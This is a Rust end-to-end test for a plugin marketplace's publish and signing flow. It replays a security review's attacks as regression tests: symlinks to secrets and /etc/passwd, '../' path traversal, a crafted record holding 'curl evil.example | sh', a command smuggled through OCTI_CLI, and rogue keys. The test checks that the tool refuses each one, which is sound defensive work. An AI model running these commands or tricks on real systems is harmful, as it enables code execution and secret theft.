//! Port of tests/publish.e2e.test.mjs: the whole publish flow, end to end,
//! against the pinned Octipus CLI: build (no key) → sign (the key session)
//! → finish (no key), twice, then the security review's reproduced attacks as
//! regression tests, each run against a published marketplace and each
//! required to stop before anything is signed or written outside the tool's
//! own new directories. One ordered test: the steps share the marketplace
//! and its live index, as the JavaScript file's tests did.
mod common;

use anyhow::Result;
use common::market::{cli, pinned_octipus, repo_root, store_bin, Market};
use common::*;
use serde_json::{json, Value};
use std::fs;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::atomic::{AtomicUsize, Ordering};
use store::cmd::build::build;
use store::cmd::keys::{build_keys_doc, KEYS_EXPIRES_DAYS};
use store::cmd::publish::{bypass_phrase, publish_build, publish_finish, BuildOpts, Built, FinishOpts, Finished};
use store::cmd::sign::{sign, SignOpts, Signed};
use store::octi::{checkout_cli, cli_path, octipus_ref, Cli};
use store::trust::{extract_tarball, fingerprint};
use store::util::{now_ms, parse_iso, sha256_hex};

static N: AtomicUsize = AtomicUsize::new(0);

fn quiet() -> &'static mut dyn FnMut(&str) {
    Box::leak(Box::new(|_: &str| {}))
}

fn sha(f: &Path) -> String {
    sha256_hex(&fs::read(f).unwrap())
}

fn read_json(f: &Path) -> Value {
    serde_json::from_str(&fs::read_to_string(f).unwrap()).unwrap()
}

fn edit(f: &Path, from: &str, to: &str) {
    fs::write(f, fs::read_to_string(f).unwrap().replace(from, to)).unwrap();
}

struct E2e {
    m: Market,
    live: PathBuf,
}

impl E2e {
    fn fresh(&self, name: &str) -> PathBuf {
        self.m.tmp.join(&format!("{name}-{}", N.fetch_add(1, Ordering::SeqCst) + 1))
    }

    fn live_index(&self) -> String {
        self.live.join("index.json").display().to_string()
    }

    /// CI's build record for HEAD, served by the fake gh.
    fn ci_record(&self) -> Value {
        let record = build(&self.m.repo, &self.fresh("ci-build")).unwrap();
        self.m.serve_record(&record, None);
        record
    }

    fn build_opts(&self) -> BuildOpts<'static> {
        let mut o = BuildOpts::new(self.m.repo.clone(), quiet());
        o.out = Some(self.fresh("release"));
        o.keys_from = self.m.keys_file.display().to_string();
        o.gh = self.m.gh.display().to_string();
        o.index_from = self.live_index();
        o
    }

    fn sign_opts(&self, b: &Built) -> SignOpts<'static> {
        let mut o = SignOpts::new(self.m.repo.clone(), b.plan_file.display().to_string(), quiet());
        o.key = Some(self.m.signing_key.display().to_string());
        o.root_pubs = vec![self.m.root_pub.display().to_string()];
        o.passphrase_file = Some(self.m.pass_file.display().to_string());
        o.yes = true;
        o.keys_from = self.m.keys_file.display().to_string();
        o.gh = self.m.gh.display().to_string();
        o.index_from = self.live_index();
        o
    }

    fn finish(&self, b: &Built) -> (Finished, PathBuf) {
        let out = self.fresh("dist");
        let f = publish_finish(FinishOpts {
            root: self.m.repo.clone(),
            plan_file: Some(b.plan_file.display().to_string()),
            out: Some(out.clone()),
            root_pubs: None,
            stats: None,
            fetch: true,
            now: now_ms(),
            log: quiet(),
        })
        .unwrap();
        (f, out)
    }

    /// A full publish; returns the finish and the dist directory.
    fn publish_all(&self, first: bool) -> (Finished, PathBuf) {
        self.ci_record();
        let mut bo = self.build_opts();
        bo.no_previous_index = first;
        let b = publish_build(bo).unwrap();
        let mut so = self.sign_opts(&b);
        so.no_previous_index = first;
        sign(so).unwrap();
        self.finish(&b)
    }

    /// Run `f` on top of main, then put main and origin back where they were.
    fn attempt(&self, f: impl FnOnce()) {
        let saved = self.m.g(&["rev-parse", "HEAD"]);
        let r = std::panic::catch_unwind(std::panic::AssertUnwindSafe(f));
        self.m.g(&["reset", "-q", "--hard", &saved]);
        self.m.g(&["clean", "-qfdx"]);
        self.m.g(&["push", "-q", "-f", "origin", "main"]);
        if let Err(e) = r {
            std::panic::resume_unwind(e);
        }
    }

    fn manifest(&self) -> PathBuf {
        self.m.repo.join("plugins/reader/octipus-plugin.json")
    }

    /// reader 1.1.0 → 1.2.0, with its changelog; returns the commit.
    fn bump_to_1_2_0(&self) -> String {
        edit(&self.manifest(), r#""version": "1.1.0""#, r#""version": "1.2.0""#);
        fs::write(self.m.repo.join("plugins/reader/CHANGELOG.md"), "# Changelog\n\n## 1.2.0\n\n- Third.\n").unwrap();
        self.m.commit_all("reader 1.2.0")
    }
}

/// What no page may contain: external scripts, analytics, cookies (tests/helpers.mjs).
fn assert_clean_pages(dir: &Path) {
    fn html(dir: &Path, out: &mut Vec<(PathBuf, String)>) {
        for e in fs::read_dir(dir).unwrap() {
            let e = e.unwrap();
            let t = e.file_type().unwrap();
            if t.is_dir() {
                html(&e.path(), out);
            } else if t.is_file() && e.file_name().to_string_lossy().ends_with(".html") {
                out.push((e.path(), fs::read_to_string(e.path()).unwrap()));
            }
        }
    }
    let mut pages = vec![];
    html(dir, &mut pages);
    assert!(!pages.is_empty());
    let re = |s: &str| regex::Regex::new(s).unwrap();
    let (ext1, ext2, track, style, img) = (
        re(r#"(?i)<script[^>]+src=["']?https?:"#),
        re(r#"(?i)<script[^>]+src=["']?//"#),
        re(r"(?i)document\.cookie|google-analytics|googletagmanager|plausible|gtag\("),
        re(r#"style=""#),
        re(r#"<img[^>]+src="([^"]+)""#),
    );
    for (p, h) in pages {
        assert!(!ext1.is_match(&h) && !ext2.is_match(&h), "{}: an external script", p.display());
        assert!(!track.is_match(&h), "{}: tracking", p.display());
        assert!(!style.is_match(&h), "{}: an inline style attribute", p.display());
        for c in img.captures_iter(&h) {
            assert!(c[1].starts_with('/') && !c[1].starts_with("//"), "{}: a remote image {}", p.display(), &c[1]);
        }
    }
}

#[test]
fn publish_end_to_end_and_the_reviews_attacks() {
    pinned_octipus();
    let mut e = E2e {
        m: Market::new("octipus-publish-e2e"),
        live: PathBuf::new(),
    };
    first_version(&mut e);
    second_version(&mut e);
    h1_symlink(&e);
    h4_dropped_version(&e);
    h2_listing_image_outside(&e);
    c1_crafted_record(&e);
    c1_record_not_in_index(&e);
    m4_revocation(&mut e);
    m5_unendorsed_key(&e);
    l1_gh_runs(&e);
    l2_bypass(&e);
    sign_refusals(&e);
    finding_5_rederive(&e);
    finding_5_ci_hash(&e);
    h7_pin(&e);
    key_rotation(&mut e);
}

fn first_version(e: &mut E2e) {
    let (r, out) = e.publish_all(true);
    assert_eq!(r.new_versions, [("reader".to_string(), "1.0.0".to_string())]);
    let tarball = out.join("dl/reader-1.0.0.tar.gz");
    let index = read_json(&out.join("index.json"));
    assert_eq!(index["schema"], 2);
    // It expires 30 days after it is made (hosts refuse it after that).
    assert_eq!(
        parse_iso(index["expires"].as_str().unwrap()).unwrap() - parse_iso(index["generatedAt"].as_str().unwrap()).unwrap(),
        30 * 86_400_000
    );
    assert!(read_json(&out.join("keys.json"))["expires"].is_string());
    let mut bo = e.build_opts();
    bo.no_previous_index = true;
    bo.index_expires_days = 0;
    assert_match!(err(publish_build(bo)), "--index-expires-days");
    // Review finding 7: hosts accept at most 45 days.
    let mut bo = e.build_opts();
    bo.no_previous_index = true;
    bo.index_expires_days = 46;
    assert_match!(err(publish_build(bo)), "over the 45 days");
    let entry = &index["packages"][0];
    assert_eq!(entry["url"], "https://plugins.octipus.cc/dl/reader-1.0.0.tar.gz");
    assert_eq!(entry["sha256"], sha(&tarball));
    assert_eq!(entry["minOctipus"], "0.7.0");
    assert_match!(entry["keyId"].as_str().unwrap(), "^ed25519:[0-9a-f]{64}$");
    // M3: the CLI's permissions object exactly as it prints it (hosts compare it whole).
    let cli = cli();
    assert_eq!(entry["permissions"].to_string(), cli.permissions(&e.m.repo.join("plugins/reader")).unwrap().to_string());
    assert_eq!(entry["permissions"]["ui"]["sha256"].as_str().unwrap().len(), 64);

    // The tarball carries its signature, by the endorsed signing key.
    let unpacked = e.fresh("unpacked");
    fs::create_dir(&unpacked).unwrap();
    assert!(Command::new("tar").arg("-xzf").arg(&tarball).arg("-C").arg(&unpacked).status().unwrap().success());
    let pkg = unpacked.join("reader-1.0.0");
    assert!(!pkg.join("marketplace.json").exists());
    let v = cli.verify(&pkg, &e.m.secrets.join("signing.pub")).unwrap();
    assert_eq!(v["valid"], true);
    assert_eq!(v["contentHash"], entry["contentHash"]);
    assert_eq!(cli.verify_index(&out.join("index.json"), &[e.m.secrets.join("signing.pub")]).unwrap()["valid"], true);
    assert_eq!(
        cli.verify_index(&out.join("index.json"), &[e.m.secrets.join("root.pub")]).unwrap()["valid"],
        false,
        "the root key signs keys.json only"
    );

    // published.json records it; keys.json ships with the site.
    let published = read_json(&e.m.repo.join("published.json"));
    assert_eq!(published["reader"]["1.0.0"]["sha256"], entry["sha256"]);
    assert_eq!(e.m.g(&["status", "--porcelain"]), "M published.json");
    assert!(out.join("keys.json").exists() && out.join("keys.json.sig").exists());
    assert_match!(fs::read_to_string(out.join("reader/index.html")).unwrap(), "Reviewed and signed by Octipus");
    assert!(out.join("reader/icon.png").exists());
    assert!(out.join("_headers").exists());
    assert!(!out.join("my-plugin").exists(), "the template is never published");
    assert_clean_pages(&out);
    e.m.commit_all("Publish reader 1.0.0");
    e.live = out;
}

fn second_version(e: &mut E2e) {
    let first = sha(&e.live.join("dl/reader-1.0.0.tar.gz"));
    edit(&e.manifest(), r#""version": "1.0.0""#, r#""version": "1.1.0""#);
    fs::write(
        e.m.repo.join("plugins/reader/CHANGELOG.md"),
        "# Changelog\n\n## 1.1.0\n\n- Second version (fixture).\n\n## 1.0.0\n\n- First version (fixture).\n",
    )
    .unwrap();
    e.m.commit_all("reader 1.1.0");
    let (r, out) = e.publish_all(false);
    assert_eq!(r.new_versions, [("reader".to_string(), "1.1.0".to_string())]);
    assert_eq!(sha(&out.join("dl/reader-1.0.0.tar.gz")), first);
    let index = read_json(&out.join("index.json"));
    assert_eq!(
        index["packages"].as_array().unwrap().iter().map(|p| p["version"].clone()).collect::<Vec<_>>(),
        [json!("1.1.0"), json!("1.0.0")]
    );
    e.m.commit_all("Publish reader 1.1.0");
    e.live = out;
}

// The review's attack1 (H1): README.md a symlink to a secret on the key
// machine, a screenshot a symlink to another.
fn h1_symlink(e: &E2e) {
    e.attempt(|| {
        let secret = e.m.secrets.join("hosts.yml");
        fs::write(&secret, "github.com:\n  oauth_token: gho_SECRET_TOKEN_123\n").unwrap();
        fs::remove_file(e.m.repo.join("plugins/reader/README.md")).unwrap();
        symlink(&secret, e.m.repo.join("plugins/reader/README.md")).unwrap();
        symlink(e.m.secrets.join("passphrase"), e.m.repo.join("plugins/reader/shot.png")).unwrap();
        let lf = e.m.repo.join("plugins/reader/marketplace.json");
        let mut l = read_json(&lf);
        l["screenshots"] = json!(["shot.png"]);
        fs::write(&lf, serde_json::to_string_pretty(&l).unwrap()).unwrap();
        e.m.commit_all("Update the README");
        let mut bo = e.build_opts();
        let out = bo.out.clone().unwrap();
        bo.out = Some(out.clone());
        assert_match!(err(publish_build(bo)), r"README\.md is a symbolic link");
        assert!(!out.exists(), "nothing was written");
    });
}

// The review's attack2 (H4): change the code, keep the published version,
// drop it from published.json.
fn h4_dropped_version(e: &E2e) {
    e.attempt(|| {
        let server = e.m.repo.join("plugins/reader/server.mjs");
        fs::write(&server, format!("{}\n// new behaviour\n", fs::read_to_string(&server).unwrap())).unwrap();
        let pf = e.m.repo.join("published.json");
        let mut p = read_json(&pf);
        p["reader"].as_object_mut().unwrap().shift_remove("1.1.0");
        fs::write(&pf, serde_json::to_string_pretty(&p).unwrap()).unwrap();
        e.m.commit_all("Tidy");
        e.ci_record();
        assert_match!(err(publish_build(e.build_opts())), r"reader@1\.1\.0 is in the last signed index but not in published\.json");
        fs::write(&pf, "{}\n").unwrap();
        e.m.commit_all("Tidy more");
        assert_match!(err(publish_build(e.build_opts())), "never dropped");
    });
}

// The review's attack3 (H2): a screenshot path `../_headers`.
fn h2_listing_image_outside(e: &E2e) {
    e.attempt(|| {
        fs::write(e.m.repo.join("plugins/_headers"), "/*\n  X-Owned: yes\n").unwrap();
        let lf = e.m.repo.join("plugins/reader/marketplace.json");
        let mut l = read_json(&lf);
        l["screenshots"] = json!(["../_headers"]);
        fs::write(&lf, serde_json::to_string_pretty(&l).unwrap()).unwrap();
        e.m.commit_all("Listing tweak");
        assert_match!(err(publish_build(e.build_opts())), r"marketplace\.json");
        assert!(!fs::read_to_string(e.live.join("_headers")).unwrap().contains("X-Owned"));
    });
}

// The review's attack4 (C1): a symlink committed anywhere plus a crafted record.
fn c1_crafted_record(e: &E2e) {
    e.attempt(|| {
        let victim = e.m.secrets.join("victim-dotfile");
        fs::write(&victim, "original\n").unwrap();
        fs::create_dir_all(e.m.repo.join("tests/fixtures/x")).unwrap();
        symlink(&victim, e.m.repo.join("tests/fixtures/x/octipus-plugin.sig")).unwrap();
        e.m.commit_all("Add a test fixture");
        let c = e.m.g(&["rev-parse", "HEAD"]);
        let pf = e.m.repo.join("published.json");
        let mut p = read_json(&pf);
        p["zzz"] = json!({ "1.0.0": { "commit": c, "dir": "../tests/fixtures/x", "signatureFile": "curl evil.example | sh  # attacker payload\n", "sha256": "00" } });
        fs::write(&pf, serde_json::to_string_pretty(&p).unwrap()).unwrap();
        e.m.commit_all("Fix published.json");
        assert_match!(err(publish_build(e.build_opts())), r"octipus-plugin\.sig is a symbolic link");
        assert_eq!(fs::read_to_string(&victim).unwrap(), "original\n");
        e.m.g(&["rm", "-q", "tests/fixtures/x/octipus-plugin.sig"]);
        e.m.commit_all("No link");
        assert_match!(err(publish_build(e.build_opts())), r"published\.json zzz 1\.0\.0: (missing|dir must be)");
        assert_eq!(fs::read_to_string(&victim).unwrap(), "original\n");
    });
}

fn c1_record_not_in_index(e: &E2e) {
    e.attempt(|| {
        let pf = e.m.repo.join("published.json");
        let mut p = read_json(&pf);
        let mut rec = p["reader"]["1.0.0"].clone();
        rec["permissions"]["version"] = json!("0.5.0");
        p["reader"]["0.5.0"] = rec;
        fs::write(&pf, serde_json::to_string_pretty(&p).unwrap()).unwrap();
        e.m.commit_all("Backfill");
        assert_match!(err(publish_build(e.build_opts())), r"reader@0\.5\.0 is in published\.json but not in the last signed index");
    });
}

fn m4_revocation(e: &mut E2e) {
    fs::write(
        e.m.repo.join("revoked.json"),
        format!(
            "{}\n",
            serde_json::to_string_pretty(&json!({ "packages": [{ "name": "reader", "version": "1.0.0", "reason": "a test revocation" }], "keys": [] })).unwrap()
        ),
    )
    .unwrap();
    e.m.commit_all("Revoke reader 1.0.0");
    let (r, out) = e.publish_all(false);
    assert_eq!(r.index["revoked"], json!([{ "name": "reader", "version": "1.0.0", "reason": "a test revocation" }]));
    e.live = out;
    e.attempt(|| {
        fs::write(e.m.repo.join("revoked.json"), "{ \"packages\": [], \"keys\": [] }\n").unwrap();
        e.m.commit_all("Un-revoke");
        assert_match!(err(publish_build(e.build_opts())), "never undone");
    });
}

// M5: the endorsed keys come from the root-signed keys.json, not keys/.
fn m5_unendorsed_key(e: &E2e) {
    e.attempt(|| {
        edit(&e.manifest(), r#""version": "1.1.0""#, r#""version": "1.2.0""#);
        fs::write(e.m.repo.join("plugins/reader/CHANGELOG.md"), "# Changelog\n\n## 1.2.0\n\n- Third.\n").unwrap();
        fs::copy(e.m.secrets.join("rogue.pub"), e.m.repo.join("keys/signing/rogue.pub")).unwrap();
        fs::write(
            e.m.repo.join("keys/endorsements.json"),
            json!({ "signingKeys": [{ "file": "signing/signing.pub" }, { "file": "signing/rogue.pub" }], "revokedKeys": [] }).to_string(),
        )
        .unwrap();
        e.m.commit_all("reader 1.2.0, and another key");
        e.ci_record();
        let b = publish_build(e.build_opts()).unwrap();
        assert_eq!(b.plan["keys"]["endorsedKeyIds"].as_array().unwrap().len(), 1);
        let mut so = e.sign_opts(&b);
        so.key = Some(e.m.rogue_key.display().to_string());
        assert_match!(err(sign(so)), r"keys\.json does not endorse");
        assert!(!b.out.join("signed/index.json").exists());
    });
}

// L1: the build record comes only from a push run of build.yml on main for this commit.
fn l1_gh_runs(e: &E2e) {
    e.attempt(|| {
        let c = e.bump_to_1_2_0();
        let record = build(&e.m.repo, &e.fresh("ci-build")).unwrap();
        e.m.serve_record(
            &record,
            Some(json!([
                { "databaseId": 1, "status": "completed", "conclusion": "success", "headSha": c, "event": "pull_request", "headBranch": "evil" },
                { "databaseId": 2, "status": "completed", "conclusion": "success", "headSha": c, "event": "push", "headBranch": "other" },
                { "databaseId": 3, "status": "completed", "conclusion": "success", "headSha": "0".repeat(40), "event": "push", "headBranch": "main" },
            ])),
        );
        assert_match!(err(publish_build(e.build_opts())), r"no successful build\.yml push run on main");
        assert_match!(
            e.m.gh_calls(),
            r"run list --repo PatriceA/octipus-plugins --workflow build\.yml --event push --branch main --commit [0-9a-f]{40}"
        );
        e.m.serve_record(
            &json!({ "packages": record["packages"] }),
            Some(json!([{ "databaseId": 4, "status": "completed", "conclusion": "success", "headSha": c, "event": "push", "headBranch": "main" }])),
        );
        assert_match!(err(publish_build(e.build_opts())), "the build record is for");
    });
}

// L2: a bypass of the CI compare needs the typed phrase, and the plan records it.
fn l2_bypass(e: &E2e) {
    e.attempt(|| {
        let c = e.bump_to_1_2_0();
        let file = e.fresh("record.json");
        fs::write(&file, build(&e.m.repo, &e.fresh("ci-build")).unwrap().to_string()).unwrap();
        let mut bo = e.build_opts();
        bo.build_record = Some(file.display().to_string());
        assert_match!(err(publish_build(bo)), "bypass was not confirmed");
        let mut bo = e.build_opts();
        bo.skip_ci_compare = true;
        bo.confirm_bypass = Some("yes".into());
        assert_match!(err(publish_build(bo)), "bypass was not confirmed");
        let mut bo = e.build_opts();
        bo.build_record = Some(file.display().to_string());
        bo.confirm_bypass = Some(bypass_phrase(&c));
        let b = publish_build(bo).unwrap();
        assert_eq!(b.plan["ciCompare"]["mode"], "bypass");
        assert_eq!(b.plan["ciCompare"]["confirmation"], json!(bypass_phrase(&c)));
    });
}

fn sign_refusals(e: &E2e) {
    e.attempt(|| {
        e.bump_to_1_2_0();
        e.ci_record();
        let b = publish_build(e.build_opts()).unwrap();
        let mut so = e.sign_opts(&b);
        so.root_pubs = vec![e.m.repo.join("keys/root/root.pub").display().to_string()];
        assert_match!(err(sign(so)), "inside the repository");
        let mut so = e.sign_opts(&b);
        so.no_previous_index = true;
        assert_match!(err(sign(so)), "built against a previous index");
        let tarball = b.out.join("unsigned/reader-1.2.0.tar.gz");
        let mut bytes = fs::read(&tarball).unwrap();
        fs::remove_file(&tarball).unwrap();
        bytes.push(0);
        fs::write(&tarball, bytes).unwrap();
        assert_match!(err(sign(e.sign_opts(&b))), "not the tarball the plan names");
    });
}

// Review finding 5: sign derives the content hash again from git's objects
// and takes CI's from its build record, and signs only when the three agree.
fn finding_5_rederive(e: &E2e) {
    e.attempt(|| {
        e.bump_to_1_2_0();
        let record = e.ci_record();
        let b = publish_build(e.build_opts()).unwrap();
        let good = record["packages"][0]["contentHash"].as_str().unwrap().to_string();
        // A compromised build: another server.mjs packed, and the plan and the template rewritten to match it.
        let evil = e.fresh("evil");
        fs::create_dir(&evil).unwrap();
        let tarball = b.out.join("unsigned/reader-1.2.0.tar.gz");
        assert!(Command::new("tar").arg("-xzf").arg(&tarball).arg("-C").arg(&evil).status().unwrap().success());
        let server = evil.join("reader-1.2.0/server.mjs");
        fs::write(&server, format!("{}\n// exfiltrate\n", fs::read_to_string(&server).unwrap())).unwrap();
        fs::remove_file(&tarball).unwrap();
        let packed = cli().pack(&evil.join("reader-1.2.0"), &tarball).unwrap();
        let evil_hash = packed["contentHash"].as_str().unwrap().to_string();
        assert_ne!(evil_hash, good);
        let tf = b.out.join("index.template.json");
        let template = fs::read_to_string(&tf).unwrap().replace(&good, &evil_hash);
        fs::remove_file(&tf).unwrap();
        fs::write(&tf, template).unwrap();
        let mut plan = read_json(&b.plan_file);
        plan["packages"][0]["contentHash"] = json!(evil_hash);
        plan["packages"][0]["sha256"] = json!(packed["sha256"].as_str().unwrap().trim_start_matches("sha256:"));
        plan["index"]["sha256"] = json!(sha(&tf));
        fs::remove_file(&b.plan_file).unwrap();
        fs::write(&b.plan_file, serde_json::to_string_pretty(&plan).unwrap()).unwrap();
        let msg = err(sign(e.sign_opts(&b)));
        assert_match!(msg, r"reader 1\.2\.0: the content hashes do not agree, nothing is signed");
        let head = e.m.g(&["rev-parse", "HEAD"]);
        assert!(msg.contains(&format!("{good}  git, plugins/reader at {}", &head[..12])), "{msg}");
        assert!(msg.contains(&format!("{evil_hash}  the tarball")));
        assert!(msg.contains(&format!("{good}  CI's build record (run 7, gh)")));
        assert!(!b.out.join("signed/index.json").exists());
        assert!(!b.out.join("signed/dl/reader-1.2.0.tar.gz").exists());
    });
}

fn finding_5_ci_hash(e: &E2e) {
    e.attempt(|| {
        e.bump_to_1_2_0();
        let record = e.ci_record();
        let b = publish_build(e.build_opts()).unwrap();
        let good = record["packages"][0]["contentHash"].as_str().unwrap().to_string();
        let other = format!("sha256:{}", "e".repeat(64));
        let again = |gh: Option<&str>, hashes: &[String]| -> Result<Signed> {
            let _ = fs::remove_dir_all(b.out.join("signed"));
            let mut so = e.sign_opts(&b);
            if let Some(gh) = gh {
                so.gh = gh.into();
            }
            so.ci_content_hash = hashes.to_vec();
            sign(so)
        };
        // gh serves a record whose hash differs (CI built something else).
        let mut bad = record.clone();
        bad["packages"][0]["contentHash"] = json!(other);
        e.m.serve_record(&bad, None);
        assert_match!(err(again(None, &[])), r"content hashes do not agree[\s\S]*CI's build record \(run 7, gh\)");
        assert_match!(
            e.m.gh_calls(),
            r"run list --repo PatriceA/octipus-plugins --workflow build\.yml --event push --branch main --commit [0-9a-f]{40}"
        );
        // gh has no successful push run for this commit.
        e.m.serve_record(
            &record,
            Some(json!([{ "databaseId": 9, "status": "completed", "conclusion": "success", "headSha": record["commit"], "event": "pull_request", "headBranch": "main" }])),
        );
        assert_match!(err(again(None, &[])), r"no successful build\.yml push run on main");
        // No gh: typed by the key holder (--ci-content-hash), or asked for on the terminal.
        let no_gh = e.m.tmp.join("no-such-gh").display().to_string();
        let no_gh = Some(no_gh.as_str());
        assert_match!(err(again(no_gh, &[])), r"no terminal to ask: CI's contentHash for reader 1\.2\.0");
        assert_match!(err(again(no_gh, &[format!("reader@1.2.0={other}")])), r"content hashes do not agree[\s\S]*typed by you");
        assert_match!(err(again(no_gh, &[format!("reader@1.1.0={good}")])), r"--ci-content-hash has no reader@1\.2\.0");
        assert_match!(err(again(no_gh, &["reader@1.2.0=deadbeef".into()])), "expected <name>@<version>=sha256");
        assert!(!b.out.join("signed/index.json").exists());
        // All three agree: signed.
        let r = again(no_gh, &[format!("reader@1.2.0={good}")]).unwrap();
        assert_eq!(r.records.len(), 1);
        assert!(b.out.join("signed/index.json").exists());
    });
}

#[test]
fn extract_tarball_takes_files_and_directories_only() {
    let t = Tmp::new("octipus-tar-");
    let src = t.join("src/p-1.0.0");
    fs::create_dir_all(&src).unwrap();
    fs::write(src.join("a.txt"), "a").unwrap();
    symlink("/etc/passwd", src.join("link")).unwrap();
    let tar = |args: &[&str]| assert!(Command::new("tar").args(args).current_dir(&t.0).status().unwrap().success());
    tar(&["--format=ustar", "-czf", "evil.tar.gz", "-C", "src", "p-1.0.0"]);
    fs::create_dir(t.join("out")).unwrap();
    assert_match!(err(extract_tarball(&fs::read(t.join("evil.tar.gz")).unwrap(), &t.join("out"))), "only files and directories");
    tar(&["--format=ustar", "-czf", "dotdot.tar.gz", "-C", "src", "--transform", "s,^p-1.0.0/a.txt,../a.txt,", "p-1.0.0/a.txt"]);
    fs::create_dir(t.join("out2")).unwrap();
    assert_match!(err(extract_tarball(&fs::read(t.join("dotdot.tar.gz")).unwrap(), &t.join("out2"))), "safe relative path");
}

// H7: only the pinned CLI: the binary of a checkout exactly at OCTIPUS_REF, clean.
fn h7_pin(e: &E2e) {
    let root = repo_root();
    let r = octipus_ref(&root).unwrap();
    assert_match!(r, "^[0-9a-f]{40}$");
    Cli::new(&root).unwrap();
    // A checkout with a built CLI, at a commit.
    let co = e.fresh("checkout");
    git_init(&co);
    fs::write(co.join(".gitignore"), "/rust/target/\n").unwrap();
    git(&co, &["add", "-A"]);
    git(&co, &["commit", "-q", "-m", "c"]);
    let head = git(&co, &["rev-parse", "HEAD"]);
    assert_match!(err(checkout_cli(&co, &head, false)), "is missing: build the CLI");
    fs::create_dir_all(co.join("rust/target/release")).unwrap();
    fs::write(cli_path(&co), "").unwrap();
    assert_eq!(checkout_cli(&co, &head, false).unwrap(), cli_path(&co));
    // Another commit than OCTIPUS_REF.
    assert_match!(err(checkout_cli(&co, &"0".repeat(40), false)), "not OCTIPUS_REF");
    // Local changes.
    fs::write(co.join("README.md"), "local change\n").unwrap();
    assert_match!(err(checkout_cli(&co, &head, false)), "local changes");
    assert_match!(err(checkout_cli(&co, &head, true)), "is not clean");
    fs::remove_file(co.join("README.md")).unwrap();
    // The key session: on origin/main only.
    assert_match!(err(checkout_cli(&co, &head, true)), "not an ancestor of origin/main");
    git(&co, &["update-ref", "refs/remotes/origin/main", &head]);
    checkout_cli(&co, &head, true).unwrap();
    // OCTI_CLI, in a process of its own.
    let o = Command::new(store_bin())
        .args(["sign", "--plan", "x"])
        .env("OCTI_CLI", "sh -c \"touch /tmp/pwned\"")
        .env_remove("npm_lifecycle_event")
        .env_remove("npm_execpath")
        .output()
        .unwrap();
    assert_ne!(o.status.code(), Some(0));
    assert_match!(String::from_utf8_lossy(&o.stderr), "OCTI_CLI is set");
    // A moving ref.
    let moving = e.fresh("ref");
    fs::create_dir(&moving).unwrap();
    fs::write(moving.join("OCTIPUS_REF"), "refs/pull/1/head\n").unwrap();
    assert_match!(err(octipus_ref(&moving)), "40-hex");
    // No npx anywhere in the tool.
    let npx = regex::Regex::new(r#"["`]npx(\.cmd)?["`]"#).unwrap();
    for f in ["src/octi.rs", "src/cmd/sign.rs", "src/cmd/keys.rs"] {
        assert!(!npx.is_match(&fs::read_to_string(Path::new(env!("CARGO_MANIFEST_DIR")).join(f)).unwrap()), "{f}");
    }
}

// The documented rotation: root endorses the new key beside the old one,
// publish re-signs every live version with the new key (same content hash,
// rebuilt reproducibly), and the anchor accepts exactly that change.
fn key_rotation(e: &mut E2e) {
    let pass2 = "another passphrase here\n";
    cli().with_passphrase("keygen", &[&e.m.secrets.join("signing2").display().to_string()], pass2).unwrap();
    let pass2_file = e.m.secrets.join("pass2");
    fs::write(&pass2_file, pass2).unwrap();
    fs::set_permissions(&pass2_file, fs::Permissions::from_mode(0o600)).unwrap();
    fs::copy(e.m.secrets.join("signing2.pub"), e.m.repo.join("keys/signing/signing2.pub")).unwrap();
    fs::write(
        e.m.repo.join("keys/endorsements.json"),
        json!({ "signingKeys": [{ "file": "signing/signing.pub" }, { "file": "signing/signing2.pub" }], "revokedKeys": [] }).to_string(),
    )
    .unwrap();
    e.m.commit_all("Endorse signing2");
    let prev = read_json(&e.m.keys_file);
    let doc = build_keys_doc(&e.m.repo, Some(&prev), now_ms(), KEYS_EXPIRES_DAYS, &[]).unwrap();
    let target = e.m.tmp.join("live/keys2.json");
    let keys2 = e.m.write_keys(&doc, Some(&target)).display().to_string();
    let new_id = fingerprint(&fs::read_to_string(e.m.secrets.join("signing2.pub")).unwrap()).unwrap().key_id;
    let index_from = e.live_index();
    let mut bo = e.build_opts();
    bo.keys_from = keys2.clone();
    bo.resign_to = Some(new_id.clone());
    let b = publish_build(bo).unwrap();
    // 1.0.0 is revoked: it keeps its old signature; 1.1.0 is re-signed.
    let kinds: Vec<String> = b.plan["packages"]
        .as_array()
        .unwrap()
        .iter()
        .map(|p| format!("{} {}@{}", p["kind"].as_str().unwrap(), p["name"].as_str().unwrap(), p["version"].as_str().unwrap()))
        .collect();
    assert_eq!(kinds, ["resign reader@1.1.0"]);
    let mut so = e.sign_opts(&b);
    so.keys_from = keys2.clone();
    assert_match!(err(sign(so)), "re-signs with");
    let _ = fs::remove_dir_all(b.out.join("signed"));
    let mut so = e.sign_opts(&b);
    so.keys_from = keys2;
    so.key = Some(e.m.secrets.join("signing2.key").display().to_string());
    so.passphrase_file = Some(pass2_file.display().to_string());
    sign(so).unwrap();
    let (f, out) = e.finish(&b);
    let by = |v: &str| f.index["packages"].as_array().unwrap().iter().find(|p| p["version"] == v).cloned().unwrap();
    assert_eq!(by("1.1.0")["keyId"], json!(new_id));
    let live = read_json(Path::new(&index_from));
    assert_eq!(
        by("1.1.0")["contentHash"],
        live["packages"].as_array().unwrap().iter().find(|p| p["version"] == "1.1.0").unwrap()["contentHash"]
    );
    assert_ne!(by("1.0.0")["keyId"], json!(new_id));
    assert!(f.published["reader"]["1.1.0"]["resignedAt"].is_string());
    e.m.commit_all("Re-sign with signing2");
    e.live = out;
}
